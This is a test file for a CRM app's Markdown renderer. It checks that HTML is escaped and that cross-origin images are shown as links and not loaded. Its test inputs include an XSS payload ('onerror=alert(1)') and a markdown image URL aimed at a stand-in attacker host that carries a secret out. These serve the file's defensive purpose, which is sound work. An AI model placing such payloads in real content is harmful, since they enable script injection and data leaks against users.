import { render, screen } from '@testing-library/react';
import { describe, it, expect } from 'vitest';
import { Markdown } from '../../client/components/crm/markdown.js';
import { keepLineBreaks } from '../../client/components/crm/line-breaks.js';

import { Markdown as RecordMarkdown } from '../../client/components/crm/record-markdown.js';

describe('record previews', () => {
  it('renders a labeled plain description immediately and keeps paragraph breaks', () => {
    const { container } = render(
      <RecordMarkdown compact>
        {'**Description:** First line\n\nNext paragraph'}
      </RecordMarkdown>,
    );
    expect(container.querySelector('strong')).toHaveTextContent('Description:');
    expect(container.querySelectorAll('p')).toHaveLength(2);
    expect(container).toHaveTextContent('Next paragraph');
  });

  it('loads the full renderer for links and keeps external images as links', async () => {
    const { container } = render(
      <RecordMarkdown compact>
        {'![chart](https://example.org/chart.png)'}
      </RecordMarkdown>,
    );
    expect(await screen.findByRole('link')).toHaveAttribute(
      'href',
      'https://example.org/chart.png',
    );
    expect(container.querySelector('img')).toBeNull();
  });
});

describe('Markdown', () => {
  it('renders GFM structure', () => {
    render(
      <Markdown compact>
        {'## Pipeline\n\n- one\n- two\n\n| a | b |\n| - | - |\n| 1 | 2 |'}
      </Markdown>,
    );
    expect(screen.getByRole('heading', { level: 2 })).toHaveTextContent(
      'Pipeline',
    );
    expect(screen.getAllByRole('listitem')).toHaveLength(2);
    expect(screen.getByRole('table')).toBeInTheDocument();
  });

  it('escapes HTML instead of rendering it', () => {
    const { container } = render(
      <Markdown compact>{'<img src=x onerror=alert(1)> plain'}</Markdown>,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container).toHaveTextContent('<img src=x onerror=alert(1)> plain');
  });

  it('shows an image from another origin as a link instead of loading it', () => {
    const leak = 'https://attacker.example/p.png?d=secret';
    const { container } = render(
      <Markdown compact>{`![chart](${leak})`}</Markdown>,
    );
    expect(container.querySelector('img')).toBeNull();
    const link = container.querySelector('a');
    expect(link).toHaveAttribute('href', leak);
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    expect(link).toHaveTextContent('chart');
  });

  it('loads images of its own origin', () => {
    const { container } = render(
      <Markdown>{'![logo](/main/assets/logo.png)'}</Markdown>,
    );
    expect(container.querySelector('img')).toHaveAttribute(
      'src',
      '/main/assets/logo.png',
    );
  });

  it('keeps single line breaks in chat replies but not inside code', () => {
    expect(keepLineBreaks('a\nb\n\nc')).toBe('a  \nb\n\nc');
    expect(keepLineBreaks('```\nx\ny\n```\nz\nw')).toBe(
      '```\nx\ny\n```  \nz  \nw',
    );
    const { container } = render(
      <Markdown compact>{'line one\nline two'}</Markdown>,
    );
    expect(container.querySelectorAll('br')).toHaveLength(1);
  });
});
